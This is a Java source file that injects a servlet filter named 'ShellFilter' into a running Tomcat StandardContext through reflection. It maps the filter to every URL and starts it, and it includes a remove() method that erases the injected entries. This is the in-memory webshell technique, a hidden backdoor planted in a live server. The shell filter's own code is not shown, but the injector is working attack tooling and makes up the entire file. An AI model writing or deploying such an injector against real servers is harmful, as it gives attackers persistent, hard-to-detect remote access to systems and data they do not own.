package org.sample.filter;

import org.sample.utils.Reflections;

import javax.servlet.Filter;
import java.util.HashMap;
import java.util.Map;

public class FilterShellInjector {

    private final Object standardContext;
    private final String filterName;
    private final String urlPattern;

    public FilterShellInjector(Object standardContext) {
        this(standardContext, "ShellFilter", "/*");
    }

    public FilterShellInjector(Object standardContext, String filterName, String urlPattern) {
        this.standardContext = standardContext;
        this.filterName = filterName;
        this.urlPattern = urlPattern;
    }

    @SuppressWarnings("unchecked")
    public boolean inject() throws Exception {
        Map<String, Object> filterDefs = (Map<String, Object>)
                Reflections.getField(standardContext, "filterDefs");
        if (filterDefs == null) {
            filterDefs = new HashMap<>();
            Reflections.setField(standardContext, "filterDefs", filterDefs);
        }

        if (filterDefs.containsKey(filterName)) {
            return false;
        }

        Filter shellFilter = new FilterShell();
        Object filterDef = Reflections.createFilterDef(filterName, shellFilter);
        filterDefs.put(filterName, filterDef);

        try {
            Map<String, Object> filterMapsObj = (Map<String, Object>)
                    Reflections.getField(standardContext, "filterMaps");
            if (filterMapsObj == null) {
                filterMapsObj = new HashMap<>();
                Reflections.setField(standardContext, "filterMaps", filterMapsObj);
            }
            Object filterMap = Reflections.createFilterMap(filterName, urlPattern);
            filterMapsObj.put(filterName, filterMap);
        } catch (Exception e) {
            Object filterMap = Reflections.createFilterMap(filterName, urlPattern);
            Reflections.invokeMethod(standardContext, "addFilterMapBefore",
                    new Class<?>[]{Class.forName("org.apache.catalina.deploy.FilterMap")},
                    filterMap);
        }

        try {
            Reflections.invokeMethod(standardContext, "filterStart",
                    new Class<?>[]{});
        } catch (Exception ignored) {}

        return true;
    }

    @SuppressWarnings("unchecked")
    public void remove() throws Exception {
        Map<String, Object> filterDefs = (Map<String, Object>)
                Reflections.getField(standardContext, "filterDefs");
        if (filterDefs != null) {
            filterDefs.remove(filterName);
        }

        Map<String, Object> filterMaps = (Map<String, Object>)
                Reflections.getField(standardContext, "filterMaps");
        if (filterMaps != null) {
            filterMaps.remove(filterName);
        }
    }
}
